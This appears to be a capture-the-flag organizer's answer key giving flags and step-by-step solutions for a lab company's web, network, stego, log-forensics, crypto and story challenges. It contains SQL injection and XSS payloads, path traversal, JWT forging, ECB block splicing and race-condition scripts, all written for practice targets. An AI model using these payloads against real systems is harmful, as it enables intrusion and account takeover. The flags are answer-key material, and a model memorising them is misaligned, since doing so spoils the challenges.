# Answer Key (organizer reference - not for participants)

Full solve steps + flags for all 33 challenges. Replace `<ip>` with the LAN
IP printed by `./event.sh up`. Tiered hints (for participants) live in
`ctfd-import/challenges.yml`, not here.

---

## Round 1: Network Recon

### 1. Diagnostics Port - `flag{n3tw0rk_r3c0n_1s_ez}`
```
nmap -p 2000-9300 -T4 <ip>
nc <ip> 7331
```
Flag is directly in the banner. Ports 2121/9200 have no flag for this
challenge (9200 leaks the clue for challenge 4).

### 2. Anonymous Drop - `flag{an0n_ftp_no_p4ssw0rd}`
```
nc <ip> 2100
USER anonymous
PASS anything
LIST
RETR flag.txt
```
Simplified text-protocol FTP simulation (not full RFC 959 - a real `ftp`
client's passive-mode data channel needs NAT config that's fragile across
Docker/Podman setups; `nc` gets the same lesson without the fragility).

### 3. The Secret Phrase - `flag{s3nd_th3_r1ght_str1ng}`
```
nc <ip> 2100        # USER anonymous, PASS x, RETR notes.txt
echo "T1BFTiBTRVNBTUU=" | base64 -d      # OPEN SESAME
nc <ip> 4444
```
Then type `OPEN SESAME` (exact case) and press enter.

### 4. Wrong Address (stretch) - `flag{h0st_h34d3r_l34k}`
The hostname is leaked in the port 9200 banner (`nc <ip> 9200`).
```
curl -H "Host: internal.tinkercorp.lab" http://<ip>:8080/
```
Any other Host header gets a generic "nothing to see here" response.

---

## Round 2: Web Exploitation

All at `http://<ip>:5000`.

### 5. Company Announcements (`/ch1`) - `flag{v13w_s0urc3_ftw}`
View Page Source (Ctrl+U), search for `flag{`. Text is styled
white-on-white so it's invisible when rendered.

### 6. Robots Don't Keep Secrets (`/robots.txt`) - `flag{r0b0ts_txt_g1v3s_1t_away}`
Visit `/robots.txt`, see `Disallow: /internal-9f3a2c`, visit that path
directly.

### 7. About Us (`/ch3`) - `flag{c0mm3nts_ar3nt_s3cr3ts}`
View Page Source, flag is inside an HTML comment (`<!-- -->`).

### 8. System Status (`/ch4`) - `flag{1nsp3ct_th3_dom}`
View Page Source shows nothing - the page fetches `/ch4/api/status` via JS
after load and inserts a `display:none` div with the flag into the live
DOM. Must use DevTools "Elements" tab (or just watch the Network tab for the
fetch response).

### 9. Session Info (`/ch5`) - `flag{c00k13_j4r_s3cr3ts}`
DevTools -> Application/Storage -> Cookies, or `document.cookie` in console.
Cookie name: `debug_flag`.

### 10. Admin Panel (`/ch6`) - `flag{r0l3_fl1p_pr1v_3sc}`
Edit the `role` cookie from `user` to `admin` in DevTools, reload the page.

### 11. My Profile (`/ch7/profile?user_id=104`) - `flag{1d0r_m4n4g3r_pwn3d}`
Your profile says "Your manager: #87". Change `user_id=104` to
`user_id=87`. No ownership check server-side (classic IDOR).

### 12. Staff Login (`/login`) - `flag{sql1_1s_n3v3r_s4f3}`
Username: `admin' OR '1'='1' -- ` (trailing space matters), any password.
Query is built via raw string concatenation.

### 13. Search TinkerCorp Docs (`/ch9/search`) - `flag{xss_st34ls_c00k13s}`
The `q` parameter is reflected unescaped. Payload:
`<script>alert(document.cookie)</script>` in the search box - the flag is
in a cookie (`search_flag`) that nothing on the page displays normally.

---

## Round 3: Steganography

Files downloadable from the web portal homepage, or in `stego/output/`.

### 14. Hidden in Binary (`01_strings.png`) - `flag{str1ngs_f1nds_1t}`
```
strings 01_strings.png | grep flag
```

### 15. Camera Metadata (`02_exif.jpg`) - `flag{ex1f_d4t4_l34ks}`
```
exiftool 02_exif.jpg
```
Look at "Artist" / "User Comment" fields.

### 16. Vacation Photo? (`03_vacation_photo.txt`) - `flag{n0t_4_txt_f1l3}`
```
file 03_vacation_photo.txt      # reveals it's actually a PNG
strings 03_vacation_photo.txt | grep flag
```

### 17. Pixel Whispers (`04_lsb.png`) - `flag{ls8_ls_my_f4v0r1t3}`
```
python3 stego/decode_lsb.py stego/output/04_lsb.png
```
Players can also use CyberChef "Extract LSB" (R, G, B, Row, bit 0) or the
`lsb_starter.py` download (blank: `value & 1`).
Flag is encoded in the least-significant bit of each pixel's R/G/B values.

---

## Prerequisites (challenges 18-23)

Appended after the stego round, so they are board challenges 18-23. They
are story-free; the story lives in the board's Operations section
(`ctfd-import/operations.yml`).
Every download is built by `python3 spy/generate_all.py` (standard library,
plus `git` for Loose Lips). It is deterministic: rerunning it gives
byte-identical files.

### 18. The Agent's Cipher (`intercepted_transmission.txt`) - `flag{tw0_l4y3rs_0f_d1sgu1s3}`
The intercepted message was ROT13'd, then Base64'd. Undo in reverse order:
```
base64 -d intercepted_transmission.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'
```
CyberChef: "From Base64", then "ROT13". After Base64 alone the flag shows as
`synt{gj0_y4l3ef_0s_q1fth1f3}`. Running ROT13 first
gives garbage, which is the point of "order matters". The description's
"turned halfway round the alphabet" is the ROT13 clue.

### 19. Redacted (`/dossier`) - `flag{bl4ck_b4rs_c0v3r_n0th1ng}`
Six bars are real: the text was replaced with `█` characters, nothing to
recover. The bar after "Night door code" in section 3 is fake: the real text
is styled `background:#000; color:#000`. The redaction log at the bottom says
section 3 was done with a "black highlighter". Any of these reveal it:
- Drag-select across the bar (it highlights in yellow).
- Ctrl+A, Ctrl+C, paste into a text editor.
- Ctrl+U, search for `flag{`.

Different from Company Announcements (ch1): there the text is invisible
(white on white, unselectable); here it is visibly "redacted" and the lesson
is that covering text is not removing it.

### 20. The Logbook (`tinkercorp_access.log`) - `flag{3am_l0g1ns_4r3_n3v3r_g00d}`
One day of portal traffic, ~1,940 lines. Every successful login (`302` on
`POST /login`) has a flag-shaped `session=` tag; ~50 are decoys.
```
grep '" 401 ' tinkercorp_access.log | awk '{print $1}' | sort | uniq -c | sort -rn | head
#   8 203.0.113.77   <- external, top of the list
#   4 10.20.4.109    <- staff member who forgot their password at 10:0x (decoy)
grep 203.0.113.77 tinkercorp_access.log
```
The intruder: 03:12-03:14, external IP, `python-requests` user agent, eight
`401`s for `k.mercer` (Head of Security, who normally logs in from
10.20.1.9 in office hours), then a `302` whose tag is the flag. Decoys that
make one signal alone insufficient: a night guard logs in cleanly at 00:2x
and 02:0x, a night owl at 23:41, a search crawler visits at night, and a
staff member fails 4 times in the morning.

### 21. Crack the Hash (`vault_dump.txt`, `wordlist.txt`, `hash_starter.py`) - `flag{stapl3rsaurus}`
`o.brandt`'s unsalted MD5 is `385bb4749385727ed5727642eae2f964`. Fill the
starter's blank with `word.encode()` and run it next to `wordlist.txt`:
```
python3 hash_starter.py           # Password found: stapl3rsaurus
# or, no Python:
while read w; do [ "$(printf %s "$w" | md5sum | cut -d' ' -f1)" = 385bb4749385727ed5727642eae2f964 ] && echo "$w"; done < wordlist.txt
```
Submit `flag{stapl3rsaurus}`. The wordlist is 200 made-up words; the answer
is word 138.

### 22. Loose Lips (`badge_service_repo.zip`) - `flag{g1t_n3v3r_f0rg3ts}`
```
unzip badge_service_repo.zip && cd badge-service
git log --oneline                 # "Add door controller config", later "Remove secrets.env ..."
git log -p | grep flag            # or: git show HEAD~3 -- config/secrets.env
```
The working tree is clean and `.gitignore` lists `config/secrets.env`. Git
objects are zlib-compressed, so `grep -r` or `strings` on the folder or the
zip finds nothing. If git complains about "dubious ownership" on a USB or
shared drive, run `git config --global --add safe.directory '*'`.

### 23. Locked Briefcase (`locked_briefcase.zip`, `desk_note.txt`) - `flag{d00r_numb3r_1s_n0t_4_p4ssw0rd}`
The sticky note says: first car's name + office door number, all lowercase.
First car: "Gherkin" (photo caption; "The Fridge" is his current car).
Door: "ROOM 417" (badge no. 5521 is the decoy). Password: `gherkin417`.
```
unzip -P gherkin417 locked_briefcase.zip && cat briefcase_contents.txt
```
The zip uses classic ZipCrypto, so `unzip`, 7-Zip and Windows Explorer all
open it.

---

## Extras (board challenges 25-28)

Appended at the end of `challenges.yml`, so they are board challenges 25-28.
Story-free. The downloads are built by `python3 extras/generate_all.py`
(standard library only, deterministic). File Clerk and Forged Badge are
`/ch10` and `/ch11` in `webapp/app.py`.

### 25. Phish Tank (`payroll_update.eml`) - `flag{tinkercorp-salary-check.example}`
Red flags in the headers: `From:` is `payroll@tlnkercorp.example` (an `l`
for the `i`), `Reply-To:` is a free-mail address, `Return-Path:` and the
first `Received:` are a bulk mailer at 198.51.100.23, and
`Authentication-Results:` has `spf=fail`, `dkim=none`, `dmarc=fail`. The
passwords go wherever the attached form posts:
```
sed -n '/^Content-Disposition: attachment/,/^--/p' payroll_update.eml | grep -E '^[A-Za-z0-9+/=]+$' | base64 -d | grep action
#   <form method="POST" action="https://tinkercorp-salary-check.example/collect.php">
```
Decoys: the logo and privacy links in the attachment point at the real
`www.tinkercorp.example`. The harvest host is only inside the Base64, so
`grep` on the raw file does not find it.

### 26. Night Watch (`winlogon_events.jsonl`) - `flag{helpdesk_adm1n}`
```
grep '"EventID": 4625' winlogon_events.jsonl | grep -o '"IpAddress": "[^"]*"' | sort | uniq -c | sort -rn
#   42 198.51.100.66   <- external; next is a staff typo at 5
grep 198.51.100.66 winlogon_events.jsonl | grep -v 4625     # 02:16:40 4624 LogonType 10 as svc_backup
grep '"EventID": 4720' winlogon_events.jsonl
```
A password spray over Remote Desktop (02:09-02:16, 7 usernames x 6 rounds)
hits `svc_backup`. At 02:18 `svc_backup` creates `helpdesk_adm1n` (4720) and
adds it to Administrators (4732). Decoys: o.brandt creates `p.menon` at 11:06
in office hours; s.paul mistypes on the VPN at 23:41; the real backup job
logs in as `svc_backup` from 10.20.0.8 at 01:00 and 04:00 (network logon,
not RDP).

### 27. File Clerk (`/ch10`) - `flag{d0t_d0t_sl4sh_3sc4p3s_th3_f0ld3r}`
`changelog.txt` says the notes moved to `/srv/clerk/private/admin_notes.txt`;
the not-found error shows the full path (`/srv/clerk/public/...`).
```
http://<ip>:5000/ch10/download?file=../private/admin_notes.txt
```
`../../../../etc/passwd` also works (fake file, for show). The "disk" is a
dict in `app.py`: the path is normalised and looked up there, so nothing
real is ever read.

### 28. Forged Badge (`/ch11`, `wordlist.txt`, `jwt_starter.py`) - `flag{w34k_s3cr3ts_f0rg3_b4dg3s}`
The `badge` cookie is an HS256 JWT, payload
`{"sub":"visitor-0412","name":"Guest Visitor","role":"visitor"}`. The secret
is `gubbrinmorwex99`, a word in the Crack the Hash `wordlist.txt`.
```
cp /challenges/jwt_starter.py /challenges/wordlist.txt ~ && cd ~
# fill the blank with `word`, set NEW_ROLE = "admin"
python3 jwt_starter.py "$(curl -sI http://10.10.10.11:5000/ch11 | grep -o 'badge=[^;]*' | cut -d= -f2)"
curl -s -b "badge=<New badge>" http://10.10.10.11:5000/ch11 | grep flag
```
In a browser: DevTools, Application/Storage, Cookies, paste the new badge
over the `badge` value, reload. `"alg": "none"` badges and edited payloads
with the old signature are rejected.

---

## Hard (board challenges 29-33)

Marked **Hard.** in their descriptions, 250-300 points, hints cost 15-50.
Files come from `python3 extras/generate_all.py`. Cut & Paste and Double
Spend are `/ch12` and `/ch13` in `webapp/app.py`; Lockpick is port 5151 in
`recon/service.py`.

### 29. Encoded Command (`sysmon_process.jsonl`) - `flag{3nc0d3d_tw1c3_st1ll_c4ught}`
At 11:47 `WINWORD.EXE` opening `Invoice_TC-88213.docm` starts
`powershell.exe -nop -w hidden -enc ...`, which then runs `whoami`,
`net group "Domain Admins"`, `nltest` and `schtasks`.
```
grep WINWORD sysmon_process.jsonl | grep -o '\-enc [A-Za-z0-9+/=]*' | cut -d' ' -f2 | base64 -d | iconv -f UTF-16LE -t UTF-8 > stage1.txt
grep -o "\$s='[^']*'" stage1.txt | cut -d"'" -f2 | base64 -d | gunzip     # $implant = 'flag{...}'
```
Decoys: `CcmExec.exe` runs `-EncodedCommand` twice (decodes to
`Get-Service CcmExec ...`), and a scheduled task runs IT's `inventory.ps1`
with plain `-File`. Stage 2 is inert (comments and variables only).

### 30. Slow Leak (`dns_queries.log`) - `flag{dns_1s_4_l34ky_p1p3}`
10.20.3.88 sends TXT queries `NNN-<30 base32 chars>.t.cdn-metrics.example`
from 13:02, every 3-9 s, partly swapped and with 5 repeats.
```
grep cdn-metrics dns_queries.log | grep TXT | awk '{print $4}' | sort -u | cut -d. -f1 | cut -d- -f2 | tr -d '\n' | tr a-z A-Z | base32 -d
```
The result is `q4_payroll_summary.csv` with `# export key: flag{...}`.
Decoys: `<32 hex>.avqs.av-vendor.example` antivirus lookups (random-looking
but spread over many clients), and ordinary `static.cdn-metrics.example` A
lookups from the same domain.

### 31. Cut & Paste (`/ch12`, `ecb_helper.py`) - `flag{3cb_bl0cks_cut_4nd_p4st3d}`
Cookie = hex(AES-128-ECB(`user=<name>&uid=<1000-9999>&role=guest` + PKCS#7));
`&` and `=` are stripped from names.
```
python3 -i /challenges/ecb_helper.py
>>> a = register("A" * 12)                           # [user=AAAAAAAAAAA][A&uid=NNNN&role=][guest+pad]
>>> b = register("B" * 11 + "admin" + "\x0b" * 11)   # [user=BBBBBBBBBBB][admin+11x0b][...]
>>> check(a[:32] + b[16:32])
```
A name of 43 A's shows two identical ciphertext blocks (the ECB tell).

### 32. Double Spend (`/ch13`) - `flag{tw0_r3qu3sts_0n3_v0uch3r}`
Redeem checks `redeemed`, sleeps 0.4 s ("payment gateway"), then credits and
sets `redeemed`. Parallel requests all pass the check.
```
W=$(curl -s -o /dev/null -c - http://10.10.10.11:5000/ch13 | awk '$6 == "wallet" {print $7}')
for i in 1 2 3 4; do curl -s -b wallet=$W -d code=WELCOME500 http://10.10.10.11:5000/ch13/redeem > /dev/null & done; wait
curl -s -b wallet=$W -X POST http://10.10.10.11:5000/ch13/buy | grep flag
```
Wallets live in `/dev/shm/ch13_wallets.db` inside the webapp container
(shared by the Gunicorn workers, gone on restart, pruned after 6 h). The slow
step is capped at 3 at a time per worker, so racing never ties up every web
thread; a "gateway busy" reply means try again with a new wallet.

### 33. Lockpick (`door_capture.txt`, port 5151) - `flag{h4nd_r0ll3d_pr0t0c0l_p1ck3d}`
Frame: `54 44` ("TD") | version `01` | command | sequence | length | payload |
XOR of all previous bytes. Commands: 01 hello (name), 02 status, 03 open
(token + door), 04 bye; replies set the high bit (81-84), errors are `ee`.
The token in the hello reply is random per connection.
```python
import socket
def f(cmd, seq, p):
    b = b"TD" + bytes([1, cmd, seq, len(p)]) + p
    x = 0
    for c in b: x ^= c
    return b + bytes([x])
s = socket.create_connection(("10.10.10.10", 5151))
s.sendall(f(1, 1, b"me")); token = s.recv(64)[6:-1]
s.sendall(f(3, 2, token + b"server-room")); print(s.recv(128))
```
Errors are readable (`bad checksum or version`, `bad sequence number,
expected N`, `bad session token`), which helps players debug.

---

## Operations (story campaign, single-player)

Operations are at `http://<ip>:8000/operations`. They chain prerequisite
skills into one story inside TinkerCorp (agency Blackbox, handler Mira,
an unnamed insider). Set 1 = Op 1 + Op 2; four fragments combine into the set flag.
All target files are built by `python3 corp/generate_corp.py` (needs Pillow).

Two shared targets (both on the event host):
- corp file share, port `10021` (talk to it with `nc`, anonymous login)
- corp intranet, `http://<ip>:10080` (a vulnerable Flask site)

### Op 1 "Opening Move"
1. **Find the building** - `flag{f0und_th3_bu1ld1ng}`
   `nmap` the host; `nc <ip> 10021`. The file-share welcome banner prints it.
2. **The dead drop** - `flag{d34d_dr0p_r0t_47}`  (fragment [1/4] THE)
   `nc <ip> 10021`, then `USER anonymous` / `PASS x` / `LIST` /
   `RETR weather_report.txt`. Decode: `base64 -d | tr 'A-Za-z' 'N-ZA-Mn-za-m'`.
   The insider's note names recruit Divya Nair, employee 2047.
3. **The cover story** - `flag{r3d4ct10n_str1k3s_ag41n}`
   `RETR IT_onboarding.txt` (username = firstname.lastname; first-day password
   = `Tinker@` + employee number). `RETR security_dossier.html`, open it, and
   select the fake black bar in section 2: it reveals `/staff-portal-login`
   and the flag.
4. **The side door** - `flag{s1d3_d00r_w1d3_0p3n}`  (fragment [2/4] NEST)
   Intranet home hides the login; `robots.txt` and a source comment reveal
   `/staff-portal-login`. Log in `divya.nair` / `Tinker@2047` (only her
   unchanged default still works). The welcome token is the flag.

### Op 2 "Night Shift"
1. **Find the admin** - `flag{1d0r_f1nds_th3_adm1n}`
   Profile loads `/api/employees/2047` (Network tab). No ownership check;
   browse IDs. `/api/employees/2041` is the IT admin, Arjun Menon - flag in
   the record.
2. **The careless selfie** - `flag{3x1f_s3lf13_l34ks}`  (fragment [3/4] IS)
   Download his photo (`/intranet-static/photos/2041.jpg`), `exiftool` it.
   The User Comment leaks the flag and helpdesk ticket #4471.
3. **Read the ticket** - `flag{sql1_r34ds_4ll_t1ck3ts}`
   Helpdesk search is SQL-injectable. Search `%' OR '1'='1' -- ` (trailing
   space). Ticket #4471 holds Arjun's temp password and the flag.
4. **Admin access** - `flag{n1ght_sh1ft_cl0ck3d_0ut}`  (fragment [4/4] OPEN)
   Log out, log in `arjun.menon` / `Helpdesk-Temp-4471`. The admin profile
   shows the flag and mentions the ops server (the Set 2 hook).

### Set 1 final
Enter the four fragments in order - `THE NEST IS OPEN` - in the "Final
transmission" box on the Operations page. Set flag `flag{th3_n3st_1s_0p3n}`,
then the "INFILTRATION COMPLETE" ending.

## Operations - Set 2: Nightingale

Set 2 starts inside the IT admin's intranet account from Op 2. Two more
shared targets:
- ops server, `ssh nightjar@<ip> -p 10022` (read-only, shared by everyone)
- Nightingale portal, `http://<ip>:10090`

Set 2 files come from `corp/set2.py` (run by `corp/generate_corp.py`). The
ops server's git history and briefcase zip are built inside its image.

### Op 3 "Second Visitor"
1. **Tracks in the log** - `flag{n1ghtj4r_l3ft_tr4cks}`  (fragment [5/9] THIS)
   Log in to the intranet as `arjun.menon` / `Helpdesk-Temp-4471`. "IT admin
   tools" links `/admin/files/ops_gateway.log` (admin only). Count 401s per IP:
   `grep '" 401 ' ops_gateway.log | awk '{print $1}' | sort | uniq -c | sort -rn`.
   `198.51.100.66` (11 failures at 03:41, then a 302) broke into `nightjar`.
   Its session tag is the flag. Every other 302 has a decoy tag.
2. **A weak key** - `flag{biryani99}`  (fragment [6/9] WAS)
   `/admin/files/ops_vault_export.txt` has unsalted MD5 hashes and says the
   service account's password is from the approved list on the file share.
   `RETR ops_password_policy.txt` on port 10021, MD5 every line, match
   `nightjar`'s hash: `biryani99`.
3. **Onto the ops server** - `flag{g1t_h1st0ry_k33ps_s3cr3ts}`  (fragment [7/9] YOUR)
   `ssh nightjar@<ip> -p 10022`, password `biryani99`. `ls -la` shows
   `.bash_history` (the intruder's trail). `cd nightingale-deploy && git log -p`:
   the deleted `secrets.env` holds `DEPLOY_TOKEN` (the flag) and the portal
   login `nightjar` / `Quiet-Wings-2026` on port 10090.

### Op 4 "Final Entry"
1. **The portal slip** - `flag{t00lt1p_t0ld_th3_s3cr3t}`
   Log in at `http://<ip>:10090`. The bars are real block characters, but
   RedactPro kept each original in the `title` tooltip. Hover the long bar in
   section 3 (or Ctrl+U, search `title=`): briefcase at
   `/srv/nightingale/briefcase.zip`, notes in `/srv/nightingale/keys/`, flag.
2. **Wrong permissions** - `flag{w0rld_r34d4bl3_00ps}`  (fragment [8/9] ENTRY)
   `ls -la /srv/nightingale/keys`: every note is `-rw-------` except
   `gopal.raman.key` (`-rw-r--r--`). `cat` it: flag + the recipe (project name
   lowercase + the asset number's digits from the login banner).
3. **The briefcase** - `flag{n0_g4dg3t_ju5t_y0u}`  (fragment [9/9] TEST)
   Banner/`/etc/motd` says asset `OPS-0419`, so the password is
   `nightingale0419`. The server is read-only, so print it:
   `unzip -p -P nightingale0419 /srv/nightingale/briefcase.zip` (or `scp -P
   10022` the zip out). The memo's last line is the flag.

### Set 2 final
`THIS WAS YOUR ENTRY TEST` in Set 2's "Final transmission" box. Set flag
`flag{th1s_w4s_y0ur_3ntry_t3st}`, then the "MISSION COMPLETE" ending with the
twist: Blackbox was TinkerHub all along, and Nightingale was how we found you.

### If the ops server misbehaves
It holds no state, so `docker compose restart corp-ops` resets it instantly.
Players cannot change files or the shared password. They can create files in
`/tmp` but cannot list it.

Known limits of one shared account (tested with 45 logins at once):
- Everyone is the same Linux user, so one player can end everyone's sessions
  (`pkill -u nightjar`) or see other players' commands with `ps`. Players
  just log in again; nothing is lost because the box holds no state. Ask the
  room not to do it. The full fix is a separate ops server per player.
- Each SSH session uses a few MB; 45 players used about 120 MB of the 512 MB
  limit and 133 of 512 processes.

---

## Full verification in one command

`./event.sh test` (or `./event.sh up`, which runs this automatically) checks
all challenges and both Operations sets end-to-end (including real SSH logins
to the ops server, if an `ssh` client is installed) and refuses to print
"ready" if anything's broken.
